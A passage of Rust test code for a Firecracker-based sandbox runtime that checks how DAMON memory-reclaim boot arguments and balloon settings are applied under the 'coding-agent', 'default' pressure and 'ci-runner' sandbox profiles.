    let (srv_b, rx_b) = spawn_mock_fc_server(
        dir_optout.join("firecracker.sock"),
        dir_optout.join("firecracker.pid"),
        "PUT /actions ",
    );
    let optout_policy = SandboxPolicy {
        profile: Some("coding-agent".to_owned()),
        guest_page_cache_reclaim: Some(mabox_control::GuestPageCacheReclaim::off()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb_optout, &spec, &optout_policy)
        .expect("launch optout");
    srv_b.join().expect("srv_b");
    let reqs_b: HashMap<String, serde_json::Value> =
        rx_b.recv().expect("reqs_b").into_iter().collect();
    let boot_b = reqs_b["PUT /boot-source HTTP/1.1"]["boot_args"]
        .as_str()
        .expect("boot_args b");
    assert!(!boot_b.contains("damon_reclaim."));
    assert!(!boot_b.contains("page_reporting.page_reporting_order="));
    runtime.destroy(&sb_optout).expect("destroy optout");

    // Case C: `default` profile with explicit `Pressure` preset + custom `min_age_ms = 3000`
    // auto-attaches a zero-static-inflation (`amount_mib = 0`, `free_page_reporting = true`) balloon.
    let sb_pressure = SandboxId::new("damon-pressure").expect("id");
    let dir_pressure = root.join("state/sandboxes/damon-pressure");
    let (srv_c, rx_c) = spawn_mock_fc_server(
        dir_pressure.join("firecracker.sock"),
        dir_pressure.join("firecracker.pid"),
        "PUT /actions ",
    );
    let pressure_policy = SandboxPolicy {
        profile: Some("default".to_owned()),
        guest_page_cache_reclaim: Some(mabox_control::GuestPageCacheReclaim {
            mode: mabox_control::GuestPageCacheReclaimMode::Pressure,
            min_age_ms: Some(3_000),
            ..mabox_control::GuestPageCacheReclaim::default()
        }),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb_pressure, &spec, &pressure_policy)
        .expect("launch pressure");
    srv_c.join().expect("srv_c");
    let reqs_c: HashMap<String, serde_json::Value> =
        rx_c.recv().expect("reqs_c").into_iter().collect();
    let boot_c = reqs_c["PUT /boot-source HTTP/1.1"]["boot_args"]
        .as_str()
        .expect("boot_args c");
    assert!(boot_c.contains("damon_reclaim.min_age=3000000"));
    assert!(boot_c.contains("damon_reclaim.wmarks_high=600"));
    assert!(boot_c.contains("damon_reclaim.wmarks_mid=400"));
    assert!(boot_c.contains("damon_reclaim.wmarks_low=150"));
    let balloon_c = reqs_c
        .get("PUT /balloon HTTP/1.1")
        .expect("pressure override must auto-attach zero-inflation FPR balloon");
    assert_eq!(balloon_c["amount_mib"], 0);
    assert_eq!(balloon_c["deflate_on_oom"], true);
    assert_eq!(balloon_c["free_page_reporting"], true);
    runtime.destroy(&sb_pressure).expect("destroy pressure");

    // Case D: `ci-runner` on the exact same DAMON kernel stays strictly isolated
    // (zero balloon, zero DAMON scan overhead).
    let sb_ci = SandboxId::new("damon-ci").expect("id");
    let dir_ci = root.join("state/sandboxes/damon-ci");
    let (srv_d, rx_d) = spawn_mock_fc_server(
        dir_ci.join("firecracker.sock"),
        dir_ci.join("firecracker.pid"),
        "PUT /actions ",
    );
    let ci_policy = SandboxPolicy {
        profile: Some("ci-runner".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb_ci, &spec, &ci_policy)
        .expect("launch ci-runner");
    srv_d.join().expect("srv_d");
    let reqs_d: HashMap<String, serde_json::Value> =
        rx_d.recv().expect("reqs_d").into_iter().collect();
    let boot_d = reqs_d["PUT /boot-source HTTP/1.1"]["boot_args"]
        .as_str()
        .expect("boot_args d");
    assert!(!boot_d.contains("damon_reclaim."));
    assert!(!reqs_d.contains_key("PUT /balloon HTTP/1.1"));
    runtime.destroy(&sb_ci).expect("destroy ci");

    let _ = fs::remove_dir_all(&root);
}
